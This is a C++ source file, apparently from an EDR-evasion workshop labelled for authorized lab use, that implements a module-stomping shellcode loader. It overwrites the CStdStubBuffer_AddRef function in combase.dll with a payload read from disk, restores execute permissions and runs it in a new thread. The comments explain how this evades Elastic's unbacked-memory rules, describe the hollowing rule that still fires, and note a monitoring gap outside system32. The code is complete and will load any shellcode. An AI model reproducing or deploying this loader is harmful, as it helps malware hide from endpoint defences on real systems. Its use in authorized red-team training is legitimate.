// ===========================================================================
// 2.1  Module (Function) Stomping — sacrificial function in combase.dll
//      EDR Evasion Techniques Workshop — Part 2 (Loader: Stomping), 2.1
//      Educational / authorized lab use only.
//
// PROBLEM (end of Part 1): every Part 1 technique executed shellcode from
//   VirtualAlloc memory — MEM_PRIVATE with no file behind it = "unbacked".
//   Elastic's rules key on exactly that (call stacks showing "Unbacked").
//
// FIX (PDF 2.1.1): load a legitimate, Microsoft-signed DLL with LoadLibraryA
//   and overwrite ONE sacrificial function with the shellcode. Execution then
//   happens from MEM_IMAGE memory backed by C:\Windows\System32\combase.dll:
//     * GetMappedFileName / System Informer report a real module
//     * call stacks (e.g. the MessageBox call) now originate in combase.dll
//
// WHY combase.dll (PDF 2.1.3):
//     * big .text section (~1.5 MB) — far larger than any test payload
//     * common DLL that raises no suspicion inside a module list
//     * CStdStubBuffer_AddRef is the sacrificial function: our process never
//       calls it, and the payload may legally spill past it into adjacent RPC
//       plumbing we never execute. VirtualProtect covers exactly
//       payload.size() bytes starting at the function — function boundaries
//       do not matter.
//
// BUILD:  x64 Native Tools Command Prompt for VS 2022
//         cl /EHsc /W4 2_1_module_stomping.cpp /Fe:2_1_module_stomping.exe
// RUN:    2_1_module_stomping.exe [calc.bin]
// OBSERVE (PDF 2.1.5):
//   * System Informer -> the new thread's StartAddress is INSIDE combase.dll
//     (in Part 1 it was in Unbacked/private memory)
//   * The Part 1 unbacked-execution rules stop firing — BUT the image
//     hollowing rule still sees the VirtualProtect RW flip on a system32 DLL
//     (its query keys on behaviors == "hollow_image", size >= 10000, target
//     path regex system32/syswow64 *.dll). Part 2.2 removes the LoadLibrary
//     half and Part 3 spoofs the protection flips. The PDF also notes that
//     monitoring only covers system32/syswow64 — DLLs loaded from elsewhere
//     are not monitored.
// ===========================================================================

#include "common.h"

static const char* kDecoyModule   = "combase.dll";
static const char* kSacrificeFunc = "CStdStubBuffer_AddRef";

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Step 1: Load the decoy module (memory backed by the DLL file) ----
    HMODULE hModule = LoadLibraryA(kDecoyModule);
    if (!hModule) {
        std::cerr << "[-] LoadLibraryA(\"" << kDecoyModule << "\") failed: "
                  << GetLastError() << "\n";
        return 1;
    }
    char szModulePath[MAX_PATH] = {};
    GetModuleFileNameA(hModule, szModulePath, MAX_PATH);
    std::cout << "[+] " << kDecoyModule << " loaded at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(hModule) << std::dec
              << "  (" << szModulePath << ")\n";
    // NOTE: never FreeLibrary this module afterwards — the payload now lives
    // inside its .text section; unloading would unmap it mid-flight.

    // ---- Step 2: Resolve the sacrificial function ----
    PVOID pTarget = reinterpret_cast<PVOID>(GetProcAddress(hModule, kSacrificeFunc));
    if (!pTarget) {
        std::cerr << "[-] GetProcAddress(\"" << kSacrificeFunc << "\") failed: "
                  << GetLastError() << "\n";
        FreeLibrary(hModule);
        return 1;
    }
    std::cout << "[+] " << kSacrificeFunc << " at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pTarget) << " (RVA 0x"
              << reinterpret_cast<UINT_PTR>(pTarget) - reinterpret_cast<UINT_PTR>(hModule)
              << ")\n" << std::dec;

    // ---- Step 3: RW flip -> stomp -> restore ----
    DWORD dwOldProtection = 0;
    if (!VirtualProtect(pTarget, payload.size(), PAGE_READWRITE, &dwOldProtection)) {
        std::cerr << "[-] VirtualProtect(RW) failed: " << GetLastError() << "\n";
        return 1;
    }
    memcpy(pTarget, payload.data(), payload.size());
    std::cout << "[+] Stomped " << payload.size() << " bytes over "
              << kSacrificeFunc << "\n";

    DWORD dwRestored = 0;
    if (!VirtualProtect(pTarget, payload.size(), dwOldProtection, &dwRestored)) {
        std::cerr << "[-] VirtualProtect(restore) failed: " << GetLastError() << "\n";
        return 1;
    }
    // dwOldProtection was PAGE_EXECUTE_READ (.text): restored, so the stomped
    // memory is executable again and its permissions look untouched.

    // ---- Step 4: Execute from the stomped (file-backed) memory ----
    DWORD dwThreadId = 0;  // out-parameter: always pass a real address
    HANDLE hThread = CreateThread(nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(pTarget), nullptr, 0, &dwThreadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Thread " << dwThreadId << " started — its StartAddress is now "
              << "inside " << kDecoyModule << " (check System Informer)\n";

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    std::cout << "[+] Payload finished (memory stays backed by " << kDecoyModule << ")\n";
    return 0;
}
